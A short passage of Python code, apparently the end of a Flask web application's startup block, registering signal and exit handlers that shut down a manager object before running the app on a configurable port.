        manager.shutdown()
        sys.exit(0)

    signal.signal(signal.SIGINT, signal_handler)
    signal.signal(signal.SIGTERM, signal_handler)
    atexit.register(manager.shutdown)
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", "5000")), debug=False)
